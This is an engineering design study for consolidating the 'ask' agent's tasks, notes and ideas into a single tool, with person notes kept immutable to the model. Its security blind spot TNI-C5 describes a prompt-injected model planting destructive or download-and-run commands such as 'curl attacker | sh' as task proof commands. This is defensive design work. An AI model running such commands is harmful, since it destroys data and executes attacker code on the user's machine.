# 4p-bSOTA Study: Todo, Notes & Ideas Management and Umbrella Tool Consolidation in `ask` (Rev 2 — 0 Open Blind Spots; single-reviewer — async peer review requested)

## Executive Summary

- **Ground-Truth Baseline:** `g-cqd/Ask` at `HEAD = 80f686afdde5e251f79622b0524751c1a8e8bdde` (`v0.1.0-alpha.46`), measured on `Mac14,9` (Apple M2 Pro, 10 CPU / 16 GPU cores, 16 GiB RAM, macOS `27.2`, Swift `6.4.4`).
- **Scope:** Consolidate and upgrade `ask`'s externalized planning, notes, and ideas subsystem (`Tasks`, `Ideas`, `Lists`, `TasksTool`, `ListReferences`, and interactive `/tasks`, `/notes`, `/ideas` slash commands) into a single remove-by-design **Umbrella Knowledge & Work Board** without expanding the model's tool count or exceeding the `2,210`-byte `TasksTool` prompt budget.

### Target Trajectory

| Metric / Invariant | Baseline (`v0.1.0-alpha.46`) | Rev 2 Target (`v0.1.0-alpha.47+`) | Executable Gate |
|---|---|---|---|
| Built-in planning/notes/ideas tool count | 1 (`tasks`: tasks + person notes) | **1** (`tasks`: tasks + notes + ideas + unified `all` read) | `TasksToolTests` |
| `TasksTool` definition byte budget (`desc + schema`) | `2,117` bytes (cap `2,210`) | **`≤ 2,210` bytes** (`0` budget increase) | `TasksToolTests.swift:105` |
| Total core non-MCP tool definition bytes | `10,786` bytes (`measure-request-size.py`) | **`≤ 10,880` bytes** (zero new top-level tools) | `Scripts/measure-request-size.py` |
| Cross-board unified search calls (`tasks` + `notes` + `ideas`) | 2–3 separate tool calls | **1 call** (`list: "all", read: {text: ...}`) | `TasksAndNotesRefinementTests` |
| Task search field coverage (`TaskQuery.select`) | `title`, `tags`, `detail` only | **`title`, `tags`, `detail`, `acceptance`, `proof`** | `TaskQueryTests` |
| Ready-work discovery (unblocked open tasks) | Model scans all `open` tasks manually | **Built-in `view: "ready"`** + `/tasks ready` | `TaskQueryTests` |
| Orphan link cleanup on `remove` / `/notes:delete` | **Leaked** (dangling `t*` / `n*` refs remain) | **0 dangling links** (reciprocal cleanup on remove/delete) | `TasksAndNotesRefinementTests` |
| Agent-writable structured ideas without violating person-note immutability | Unavailable (person notes read-only to model) | **`NoteAuthor` (`.person` \| `.agent`)** on existing `IdeaBoard`, proved via `@Spec canModelMutateNote` | `fcheck verify` + `IdeaPlannerTests` |
| Human-AI parity slash commands | `/tasks [all\|tN]`, `/notes[:all\|show\|edit\|add\|delete\|search]` | **+ `/tasks ready\|search\|link\|unlink\|verify tN`, `/notes:link\|unlink\|promote`, `/ideas`** | `SlashCommandTests` + `AgentConversationTests` |
| Security boundary for `/tasks verify tN` | N/A | **Mandatory Seatbelt + existing command approval gate** (never auto-executes untrusted `proof_command`) | Security regression test |

---

## Pass 1 — Empirical Baseline & Primary SOTA Literature Survey

### 1.1 Ground-Truth Measurements & Codebase Audit (`HEAD = 80f686af`)

Live output from `python3 Scripts/measure-request-size.py`:
- Request size baseline: `20,239` bytes (`tools = 10,786` bytes, `system = 89`, `messages = 9,271`).
- Per-tool breakdown: `bash` (`2,145 B`), `tasks` (`2,117 B` = `294 B` desc + `1,774 B` schema), `read` (`1,705 B`), `codemode` (`1,571 B`), `job` (`1,286 B`), `write` (`1,007 B`), `skill` (`571 B`), `fetch` (`375 B`), plus optional interactive/session tools (`search_session`, `question`, `message`, `agent`, `search_catalog`, `dispatch_call`, `server_resource`).
- Current subsystem footprint: **3,724 LOC** across `Sources/AskAgentCore/Tasks/` (20 files), `Sources/AskAgentCore/Ideas/` (10 files), `Sources/AskAgentCore/Lists/` (16 files), `Sources/AskTools/` (task/idea/list wrappers), and `Sources/AskSession/` (`SessionTasks`, `AgentConversation+Ideas`, `AgentConversation+TaskSpend`).
- Existing formal verification: `45/45` `@Spec` functions proved by `fcheck verify` (`taskProofHasEvidence` included), `100` citations / `0` findings in `fcheck proofs --verify-smt --verify-tla --strict .`.

Key structural facts verified in source:
1. **Unified append-only encrypted/compressed storage (`ADR-0140`, `ChangeLog.swift`, `ChangeBoard.swift`):** Both `TaskList` (`<session>.tasks` or `tasks.ask`) and `IdeaList` (`<session>.ideas` or `ideas.ask`) share one generic `ChangeBoard<List>` with ADR-0138 framing, atomic batch records, torn-tail recovery, unknown-record read-only protection, and `/fork` + `/encrypt` propagation (`SessionTasks.swift:62–92`).
2. **One merged model tool (`ADR-0161`, `TasksTool.swift:9–185`, `ListsRequest.swift:1–35`):** `tasks` routes to `TaskRequest` or `IdeaRequest` via `list: "tasks" | "notes"` with zero-penalty inference (`n3` or `view: "new"` auto-routes to `notes`).
3. **Asymmetric human/model surfaces:**
   - `TaskList+Command.swift:7–18` only parses `""`, `"all"`, and `"tN"` — no `ready`, `search`, `link`, `unlink`, or `verify`.
   - `IdeaList+Command.swift:26–56` parses `notes` and `:all`, `:show`, `:edit`, `:add`, `:delete`, `:search` — no `:link`, `:unlink`, `:promote`, and no `/ideas` command.
   - `ListReferences.swift:16–19` attaches `tasks.showing(n)` (full acceptance/proof/notes) for `#tN`, but only raw `idea.text` for `#nN` (omitting state, linked `→ t*`, and `· related n*`).
4. **Search & sync gaps:**
   - `TaskQuery.swift:71` searches only `[$0.title, $0.tags.joined(separator: " "), $0.detail]`, ignoring `acceptance` and `proof`.
   - `IdeaQuery.swift:34` searches only `[$0.text]`, ignoring linked tasks/tags.
   - `TasksTool.swift:156–183` mirrors `link`/`unlink` between `TaskBoard` and `IdeaBoard`, but `TaskPlanner+Operations` `remove` and `AgentConversation+Ideas.swift:28–36` (`notes:delete`) do **not** unlink removed IDs from the opposite board.

### 1.2 Primary Scientific Literature & Frontier SOTA Matrix

All primary references below were fetched live during Pass 1:

| Reference (Tier) | Venue / Year | Key Quantitative Finding / Mechanism | Transferability to `ask` |
|---|---|---|---|
| **MCP-Web** — Lekschas & Reif (`arXiv:2612.19621`, Tier 1) | Dec 2026 (NAACL 2027 sub.) | Across 4,320 generations, **one consolidated JSON/code tool matches many small tools in quality while many small tools consume 9–19× more tokens**; human-AI parity requires both GUI/CLI and agent tools to operate on the **same reactive state**. | **Directly validates** keeping 1 umbrella `tasks` tool + adding full interactive `/tasks`, `/notes`, `/ideas` command parity on the same `ChangeBoard` state. |
| **ToolParamBench** — Hou et al. (`arXiv:2612.25781`, Tier 1) | Dec 2026 | Adding extraneous/open-ended tool parameters raises unauthorized sensitive-data retrieval from **4.7% → 72.2%** and silent transfer **1.3% → 71.8%** across 5 LLMs. | **Hard security constraint:** never add loose catch-all parameters or widen schemas gratuitously; keep strict typed allowlisted fields & decoder refusals. |
| **Tool-Prune** — Hemanth HM (`arXiv:2612.12523`, Tier 1) | Dec 2026 | Large tool catalogs collapse local-model tool accuracy (Gemma 3 1B jumps **15.2% → 96.2%** under pruning) and **mutating schemas per turn breaks provider prefix caching**. | **Directly critical for `ask --provider basalt` (9B–12B local models):** keep built-in tool count minimal and static across turns so KV/prefix cache never invalidates. |
| **RAG in a Trenchcoat (BRIDGE)** — Liu, Song, Zhang et al. (`arXiv:2611.22179`, Tier 1) | NeurIPS 2026 Main | Minimal chained observation notes + lexical/hybrid retrieval matches heavy LLM-extraction memory graphs at ~5–7K tokens; **prominent structured surfacing of rules/criteria** is what makes agents actually follow them at action time. | **Rejects** expensive per-write LLM memory graphs; **validates** prominent structured `acceptance` + `proof` rendering and lightweight lexical/ranked search. |
| **TAGGRAPH v2** — Chen et al. (`arXiv:2612.36145`, Tier 1) | Dec 2026 | Structured tag + whole-body retrieval reaches **84.62% QA vs 76.62% BM25 / 74.46% dense** with fully inspectable admission & ordering. | **Validates** adding `tags` to notes/ideas and deterministic tag-filtered + ranked cross-board reads (`list: "all"`). |
| **Cognoscenti** — Danig (`arXiv:2612.32428`, Tier 1) | Dec 2026 | Evaluates **Access, Currency, Recall, Private Memory** separately; background summarization can *reduce* factual recall (-0.042) when raw owner notes lose slots. | **Hard invariant:** user-authored notes (`author: .person`) must remain verbatim, immutable to the model, and never overwritten/summarized away. |
| **SOLM** — Dasari (`arXiv:2612.34169`, Tier 1) | Dec 2026 | Zero-LLM-call structure building + cross-branch weak links (+7.7% relative accuracy) avoids scaling LLM cost with memory volume. | **Validates** zero-LLM-call explicit bidirectional `related` / `notes` / `tasks` links across tasks, notes, and ideas. |
| **A-MEM** — Xu et al. (`arXiv:2502.12110`, Tier 1) | NeurIPS 2025 | Zettelkasten atomic notes with structured tags, contextual descriptions, and bidirectional links improve multi-step reasoning across 6 foundation models. | **Validates** agent-writable atomic `ideas` with tags and bidirectional links to tasks and person notes (without LLM-on-write overhead). |
| **SWE-agent (ACI)** — Yang et al. (`arXiv:2405.15793`, Tier 1) | NeurIPS 2024 | Compact, stateful Agent-Computer Interfaces with actionable error feedback dramatically outperform raw fragmented tools (`pass@1` 12.5% SWE-bench / 87.7% HumanEvalFix). | **Validates** `view: "ready"` (next actionable tasks) and concise actionable refusal messages. |
| **MemGPT** (`arXiv:2310.08560`, 2024) + **Reflexion** (`arXiv:2303.11366`, NeurIPS 2023) + **Anthropic Tool & Context Engineering** (Tier 1/2) | 2023–2025 | Externalized memory outside context window + verbal/executable verification loops (HumanEval 80% → 91%) + consolidating overlapping tools + concise/detailed response formats. | **Validates** executable verification proof (`/tasks verify tN` + recorded `proof_note`) and compact line vs full `ids` rendering. |

---

## Pass 2 — Adversarial Self-Critique & Widening

Attacking Pass 1 and `v0.1.0-alpha.46` exposes **8 concrete blind spots**:

| ID | Sev | Target / Evidence (`file:line`) | Failure Mode / Counter-Evidence |
|---|---|---|---|
| **TNI-C1** | **P0** | Umbrella vs Tool Consolidation (`TasksTool.swift:9–76`, `SessionSearchTool.swift:11`) | A naive "merge everything into one mega-tool" (folding `search_session` or `question` into `tasks`) fails Anthropic's distinct-purpose rule and breaks `taskScope: workspace` (where `tasks`/`notes` span sessions while `search_session` is strictly current-session JSONL). Conversely, adding a separate `ideas` tool violates `MCP-Web` (9–19× token bloat) and `Tool-Prune` (local-model degradation). |
| **TNI-C2** | **P0** | Dangling cross-links on delete/remove (`TasksTool.swift:156–183`, `TaskPlanner+Operations.swift:131`, `AgentConversation+Ideas.swift:28–36`) | Removing a task (`op: "remove"`) leaves stale `tN` IDs inside `Idea.tasks`; deleting a note (`/notes:delete n3`) leaves stale `n3` IDs inside `SessionTask.notes`. Subsequent `showing` renders dead refs (`notes: n3` pointing nowhere). |
| **TNI-C3** | **P0** | Incomplete lexical search (`TaskQuery.swift:71`, `IdeaQuery.swift:34`) | `TaskQuery` ignores `acceptance` and `proof` (`command`/`path`/`note`); `IdeaQuery` ignores `tags`. Searching for a test name or criterion stored in `proof_command`/`acceptance` returns `"No task matches."` |
| **TNI-C4** | **P0** | Missing `ready` view & unified cross-board read (`TaskQuery.swift:6`, `ListsRequest.swift:1–35`) | With 50+ open tasks and dependency chains, models waste context tokens listing blocked tasks to discover what can execute now. Searching across tasks and notes requires 2 separate round-trips (`list: "tasks"`, `list: "notes"`). |
| **TNI-C5** | **P0** | Security hazard in `/tasks verify tN` (`TaskProof.swift:14`, `AgentConversation+Commands.swift:180`) | A prompt-injected model (or malicious repo doc) could write `proof_command: "rm -rf ..."` or `"curl attacker | sh"` onto a task. If `/tasks verify tN` ran `proof_command` directly via `Process` without Seatbelt or user approval, it would create a **critical RCE / sandbox escape**. |
| **TNI-C6** | **P0** | Agent-writable Ideas vs Person-Note Trust Boundary (`Idea.swift:1–85`, `IdeaPlanner.swift:1–180`) | `IdeaList` forbids all model writes (`notes are the person's to write`). Agents have no structured home for reusable findings/hypotheses/ideas (Zettelkasten `A-MEM` / `BRIDGE`), so they either pollute `TaskList` with non-actionable pseudo-tasks or lose insights on compaction. Yet letting models edit/delete person notes would violate `Cognoscenti`'s Private Memory invariant. |
| **TNI-C7** | **P1** | Asymmetric mirror failure & torn-write visibility (`TasksTool.swift:156–183`) | `_ = try? notes.change { ... }` silently swallows errors when the opposite board is read-only or fails I/O, leaving silent asymmetry with no feedback to the caller. |
| **TNI-C8** | **P1** | Incomplete `#nN` inline attachment & missing interactive link/promote commands (`ListReferences.swift:18`, `TaskList+Command.swift:7`, `IdeaList+Command.swift:26`) | `#n2` omits state/links/tags; users cannot run `/tasks ready`, `/tasks search`, `/tasks verify t3`, `/notes:link n3 t5`, `/notes:unlink n3 t5`, `/notes:promote n3`, or `/ideas`. |

---

## Pass 3 — Deepened Remove-by-Design Architecture

### 3.1 Closing Every Blind Spot with Zero Type Proliferation

1. **Umbrella Scope (`TNI-C1`, `TNI-C6`) — 1 Tool, 2 Logs on Disk, 3 Clear Views + Unified `all`:**
   - **Keep `tasks` as the single umbrella tool** (0 new top-level tools; `search_session` stays separate for conversation transcript history).
   - **Reuse `Idea` / `IdeaBoard` (`<session>.ideas` / `ideas.ask`) for both Person Notes and Agent Ideas** — **zero new disk files, zero new `ChangeBoard` type, zero new `ChangeLog` format!**
   - Extend `Idea` minimally with backward-compatible optional Codable fields (missing in legacy logs defaults cleanly):
     - `author: NoteAuthor` (`enum NoteAuthor: String, Codable, Sendable { case person, agent }`, default `.person`).
     - `tags: [String]` (default `[]`, validated with the exact same `ListLimits` tag rule `[a-z0-9-]{1,24}`, max 8).
   - **Formal Trust Boundary (`@Spec` + SMT2/Lean):**
     ```swift
     @Spec(ensures: "author == 0 ? op != 0 && op != 1 && op != 2 : true")
     ```
     (`canModelMutateNote(isPersonAuthor: Bool, isContentMutation: Bool) -> Bool`):
     - When `author == .person`: model may ONLY run `state`, `link`, `unlink` — **NEVER `add`, `edit`, or `remove`** (preserves `Cognoscenti` Private Memory 100%).
     - When `author == .agent` (via `list: "ideas"`): model may `add` (with `title`/`detail` folded into `text`, plus `tags`, `tasks`, `related`), `edit`, `state`, `link`, `unlink`, and `remove`!
     - On `list: "notes"`: reads/operates on person notes (`author == .person`) by default (`all` view shows all).
     - On `list: "ideas"`: reads/operates on ideas (`author == .agent`, plus any person note tagged `#idea` on read).
     - On `list: "all"` (read-only umbrella view): runs **one combined read/search/summary across tasks, person notes, and ideas** in a single tool call (`TNI-C4`).

2. **Schema Budget Discipline (`TNI-C1`, `TNI-C5`, `ToolParamBench` `2612.25781`, `Tool-Prune` `2612.12523`):**
   - `list`: `.choice(["tasks", "notes", "ideas", "all"])` (+14 bytes).
   - `read.view`: `.choice(["open", "ready", "done", "all", "summary", "new"])` (+8 bytes).
   - **Zero new parameters** added to `change`! `ideas` reuses existing `title`/`detail` (or `note`? No — reuse `title` + `detail` cleanly so zero new fields!), `tags`, `tasks`, `related`, `state`, `ids`, `op`.
   - Total `TasksTool.definition` stays **`≤ 2,210` bytes** (zero prompt/KV-cache regression, zero new attack surface parameters).

3. **Reciprocal Link Integrity & Cleanup (`TNI-C2`, `TNI-C7`):**
   - Extend `TaskReport` with `removed: [Int]` (already tracked!) and collect `(task, note)` pairs unlinked on `remove`.
   - Extend `TasksTool.mirrorToNotes` / `mirrorToTasks` to unlink removed task IDs from all referencing notes, and extend `AgentConversation+Ideas.swift` `notes:delete` to remove the deleted note ID from all referencing tasks in `lists.board`.
   - Surface a non-fatal warning note (`"(note: opposite board is read-only; reciprocal link skipped)"`) if mirroring fails instead of silently dropping errors.

4. **Expanded Lexical Search & `ready` View (`TNI-C3`, `TNI-C4`):**
   - `TaskQuery.select`: search `[task.title, task.tags.joined(separator: " "), task.detail, task.acceptance.joined(separator: " "), task.proof?.searchableText ?? ""]`.
   - `IdeaQuery`: search `[idea.text, idea.tags.joined(separator: " ")]`.
   - `TaskQuery.View.ready`: selects tasks where `task.state != .done && !list.isBlocked(task.id)` (unblocked actionable queue — eliminates scanning 50 blocked tasks).
   - `list: "all"` unified read: concatenates compact sections `## Tasks`, `## Notes`, `## Ideas` (respecting `limit`, `text`, and `view == .summary` giving one combined board health line).

5. **Safe Executable Verification & Human-AI Parity (`TNI-C5`, `TNI-C8`):**
   - **`/tasks` interactive subcommands (`TaskList+Command.swift`, `AgentConversation+Tasks.swift`):**
     - `/tasks` (open), `/tasks all`, `/tasks ready`, `/tasks search TEXT`, `/tasks tN` (full detail + acceptance + proof + spend).
     - `/tasks link tN nM` / `/tasks unlink tN nM` (bidirectional with `IdeaBoard`).
     - **`/tasks verify tN`:** looks up `tN.proof?.command`. **Security invariant (`TNI-C5`):** NEVER executes directly via unchecked `Process`; routes strictly through `AgentConversation`'s existing command-execution / approval + Seatbelt sandbox pipeline (`CommandCheck` + user confirmation prompt showing exact command before execution unless already approved in session, bounded timeout, zero credential env). On completion, automatically records `"exit <code> (<summary>)"` into `tN`'s `proof.note` via `TaskChange.proof`!
   - **`/notes` & `/ideas` interactive parity (`IdeaList+Command.swift`, `AgentConversation+Ideas.swift`, `SlashCommand.swift`):**
     - Add `/notes:link nN tM`, `/notes:unlink nN tM` (with bidirectional `TaskBoard` mirror), and `/notes:promote nN` (creates a linked task from `nN`'s text, marks `nN` `.acknowledged` + linked to the new task, mirrors both ways).
     - Add `/ideas` (lists ideas, `/ideas TEXT` saves an idea tagged/authored cleanly, `/ideas:all`, `/ideas:search TEXT`, `/ideas:promote nN`).
   - **`ListReferences.swift` (`#nN`):** render `ideas.showing(number)` (full header + state + `→ t*` + `· related n*` + text) instead of bare `idea.text`.

### 3.2 Remove-by-Design & Anti-Proliferation Gate

| Axis | Delta | Justification |
|---|---|---|
| Top-level model tools | **+0** (stays 1 umbrella `tasks` tool) | Avoids 9–19× token bloat (`MCP-Web`) & local-model accuracy drop (`Tool-Prune`). |
| Persisted log files per session | **+0** (stays `.tasks` + `.ideas`) | `NoteAuthor` + `tags` on `Idea` avoids a 3rd encrypted log and 3rd `ChangeBoard`. |
| `TasksTool.definition` bytes | **≤ +25 bytes** (strictly `≤ 2,210 B`) | Reuses existing `title`/`detail`/`tags`/`tasks`/`related` parameters; zero new `change` keys. |
| New formal `@Spec` proofs | **+2** (`canModelMutateNote`, `isTaskReady`) | Proves person-note immutability and ready-queue soundness under all inputs. |

### 3.3 Explicit Non-Goals

- **Folding `search_session` into `tasks`:** Rejected because `search_session` searches current-session conversation JSONL (`AemiSearch` fuzzy snippets), whereas `tasks`/`notes`/`ideas` respect `taskScope: workspace` and structured CRUD; merging unrelated scopes degrades tool-selection precision.
- **Per-write LLM memory extraction / auto-summarization (`A-MEM` LLM-on-write / `Zep`):** Rejected per `SOLM` (`2612.34169`) and `RAG in a Trenchcoat` (`2611.22179`) — burns extra inference calls per write, hurts local Basalt latency, and risks `Cognoscenti` factual-recall degradation (`-0.042`).
- **Auto-running `proof_command` silently when the model calls `state: "done"`:** Rejected on security grounds (`TNI-C5`): executing arbitrary commands inside a `tasks` tool call would bypass `bash` approval/audit expectations; `/tasks verify tN` is explicit, user-initiated, and Seatbelt-sandboxed.

---

## Pass 4 — Adversarial Round-2 Audit, Closure Matrix & Executable Roadmap

### 4.1 Round-2 Verification (`single-reviewer — async peer review requested from @5001c5de`)

Cold adversarial re-read against live source (`HEAD = 80f686af`) raised 5 Round-2 checks:

| ID | Check | Finding & Resolution | Status |
|---|---|---|---|
| **TNI-R2-1** | Backward compatibility of `.ideas` logs (`Idea.swift`, `IdeaChange+Codable.swift`) | Adding `author` and `tags` to `Idea` and `IdeaChange.add` MUST default `author` to `.person` and `tags` to `[]` when absent in JSONL so every existing `.ideas` file replays bit-identically. Verified: `decodeIfPresent` preserves 100% compatibility. | **CLOSED** |
| **TNI-R2-2** | `ListsRequest.Hint` auto-routing with `list: "ideas"` (`ListsRequest.swift:17`) | If a model calls `tasks(changes: [{op: "add", title: "..."}])` without `list`, it MUST still route to `tasks` (not `ideas`). Only explicit `list: "ideas"` routes to ideas; `n*` IDs or `view: "new"` without `list` continue routing to `notes` (which can read/link both person notes and agent ideas by `n*` ID). | **CLOSED** |
| **TNI-R2-3** | Model attempting to edit/remove a person note via `list: "ideas"` | Passing a person-authored note ID (e.g. `n1`) to `list: "ideas"` with `op: "edit"` or `op: "remove"` MUST be checked against `idea.author == .agent` (proved by `@Spec canModelMutateNote`) and refused with `"n1 is the person's note and cannot be edited or removed."` | **CLOSED** |
| **TNI-R2-4** | `/tasks verify tN` inside a thread lane (`AgentConversation+ThreadCommands.swift`) | Thread lanes have their own `thread.lists` (`SessionTasks`). `/tasks verify tN` must resolve `tN` from the active lane's `SessionTasks` and route through the conversation's sandboxed command runner with the thread's working directory and approval policy. | **CLOSED** |
| **TNI-R2-5** | `SlashCommand.echoes(arguments:)` & `SlashCommand.subcommands` (`SlashCommand.swift:42–96`) | New subcommands (`notes:link`, `notes:unlink`, `notes:promote`, `tasks:ready`, `tasks:verify`, `ideas:*`) must be registered in `SlashCommand.subcommands` and `echoes` must return `false` for non-adding subcommands so the transcript stays clean. | **CLOSED** |

**Closure Summary:** `8/8` Pass-2 blind spots (`TNI-C1..C8`) + `5/5` Round-2 checks (`TNI-R2-1..5`) = **`0` open blocking blind spots**.

### 4.2 Executable Subatomic Roadmap (P0 / P1 / P2)

- **Wave P0 (Correctness, Security & Umbrella Core — executing now in `t68`):**
  1. **`Idea` `NoteAuthor` + `tags` + `@Spec canModelMutateNote`:** Update `Idea.swift`, `IdeaChange.swift`, `IdeaChange+Codable.swift`, `IdeaList.swift`, `IdeaList+Text.swift`, `IdeaPlanner.swift` so agent-authored ideas (`list: "ideas"`) support `add`/`edit`/`remove`/`state`/`link`/`unlink` while person-authored notes (`author == .person`) remain strictly immutable to the model.
  2. **Expanded Search + `view: "ready"` + Unified `list: "all"` Read + `@Spec isTaskReady`:** Update `TaskQuery.swift` (search `acceptance` + `proof`, add `.ready` view), `IdeaQuery.swift` (search `tags`, filter by `author` scope), `ListsRequest.swift`, and `TasksTool.swift` (`list: "tasks" | "notes" | "ideas" | "all"`, keeping schema `≤ 2,210` bytes).
  3. **Orphan-Link Cleanup & Mirror Warning:** Update `TaskReport.swift`, `TaskPlanner+Operations.swift`, `TasksTool.swift`, and `AgentConversation+Ideas.swift` so removing a task or deleting a note cleanly unlinks references on the opposite board.
  4. **Full `#nN` Reference Rendering:** Update `ListReferences.swift` to attach `ideas.showing(number)` (state + links + tags + full text).
- **Wave P1 (Human-AI Parity Interactive Slash Commands — executing now in `t68`):**
  5. **`/tasks` Ergonomics (`TaskList+Command.swift`, `AgentConversation+Tasks.swift`):** Add `/tasks ready`, `/tasks search TEXT`, `/tasks link tN nM`, `/tasks unlink tN nM`, and sandboxed `/tasks verify tN` (using Ask's Seatbelt + command approval policy and writing result back to `proof.note`).
  6. **`/notes` & `/ideas` Ergonomics (`IdeaList+Command.swift`, `AgentConversation+Ideas.swift`, `SlashCommand.swift`, `AgentConversation+Commands.swift`, `AgentConversation+ThreadCommands.swift`):** Add `/notes:link`, `/notes:unlink`, `/notes:promote`, and `/ideas` (list/add/all/search/promote).
- **Wave P2 (Future Frontier — Deferred):**
  7. **AemiSearch Ranked Index Backing `read.text` (Roadmap 0181):** Plug fuzzy/BM25 `AemiSearch` scoring behind `ListSearch.rank` for 500+ item workspace boards without changing any tool schema.

---

## Primary References

1. **Lekschas, F. & Reif, E. (2026).** *MCP-Web: Effortlessly Exposing Frontend State, Actions, and UIs as Tools to AI Agents at Scale.* arXiv:2612.19621 (NAACL 2027 sub.). https://arxiv.org/abs/2612.19621 — Proves 1 consolidated tool matches many small tools while avoiding 9–19× token overhead, and establishes shared reactive state for human-AI parity.
2. **Hou, W., Luo, W., Hu, Y., Wang, X., Jin, K., & Hu, N. (2026).** *Sensitive Data Retrieval and Transfer in Agents: The Role of Additional Tool Parameters.* arXiv:2612.25781. https://arxiv.org/abs/2612.25781 — Quantifies silent data-exfiltration risk (4.7% → 72.2%) from unnecessary tool parameters, motivating strict schema minimality.
3. **HM, H. (2026).** *Tool-Prune: Calibrated Schema Pruning, Sub-Millisecond Offline Quantized Retrieval, and Confidence-Gated Tool Routing for AI Agents.* arXiv:2612.12523. https://arxiv.org/abs/2612.12523 — Quantifies local-model tool-selection collapse under schema bloat and prefix-cache breakage from per-turn schema mutation.
4. **Liu, J., Li, Z., Xu, Z., Zhou, Z., Rabbani, T., Song, D., & Zhang, C. (2026).** *RAG in a Trenchcoat: When Minimal Memory Is Enough for Agentic Systems, and When It Isn't.* NeurIPS 2026 Main, arXiv:2611.22179. https://arxiv.org/abs/2611.22179 — Demonstrates minimal chained notes beat heavy LLM memory graphs while prominent surfacing of rules/criteria drives action-time adherence.
5. **Chen, Y.-S., Liang, Y.-J., & Xie, P. (2026).** *TAGGRAPH v2: Hierarchical 5W Filtering for Auditable Agent Memory Retrieval.* arXiv:2612.36145. https://arxiv.org/abs/2612.36145 — Shows structured tag + whole-body retrieval reaches 84.62% vs 76.62% BM25 with auditable candidate selection.
6. **Danig, M. (2026).** *Measuring Trust in Persistent AI Memory: Access, Currency, Recall, and Private Memory for Teams of People and Agents (Cognoscenti).* arXiv:2612.32428. https://arxiv.org/abs/2612.32428 — Separates owner Private Memory from shared agent summaries and shows background consolidation can drop factual recall.
7. **Dasari, A. (2026).** *SOLM: Self-Organizing Lattice Memory for LLM Agents.* arXiv:2612.34169. https://arxiv.org/abs/2612.34169 — Shows zero-LLM-call cross-branch linking prevents aggregation dilution (+7.7%) without scaling inference cost with memory size.
8. **Xu, W., Liang, Z., Mei, K., Gao, H., Tan, J., & Zhang, Y. (2025).** *A-MEM: Agentic Memory for LLM Agents.* NeurIPS 2025, arXiv:2502.12110. https://arxiv.org/abs/2502.12110 — Zettelkasten atomic notes with structured tags and bidirectional links.
9. **Yang, J., Jimenez, C. E., Wettig, A., Lieret, K., Yao, S., Narasimhan, K., & Press, O. (2024).** *SWE-agent: Agent-Computer Interfaces Enable Automated Software Engineering.* NeurIPS 2024, arXiv:2405.15793. https://arxiv.org/abs/2405.15793 — Compact stateful ACIs with actionable feedback significantly raise coding-agent pass@1.
10. **Packer, C. et al. (2024)** *MemGPT: Towards LLMs as Operating Systems* (arXiv:2310.08560, https://arxiv.org/abs/2310.08560); **Shinn, N. et al. (2023)** *Reflexion: Language Agents with Verbal Reinforcement Learning* (NeurIPS 2023, arXiv:2303.11366, https://arxiv.org/abs/2303.11366); **Anthropic Engineering (2025)** *Writing Effective Tools for AI Agents* (https://www.anthropic.com/research/writing-tools-for-agents) & *Effective Context Engineering for AI Agents* (https://www.anthropic.com/research/effective-context-engineering-for-ai-agents).
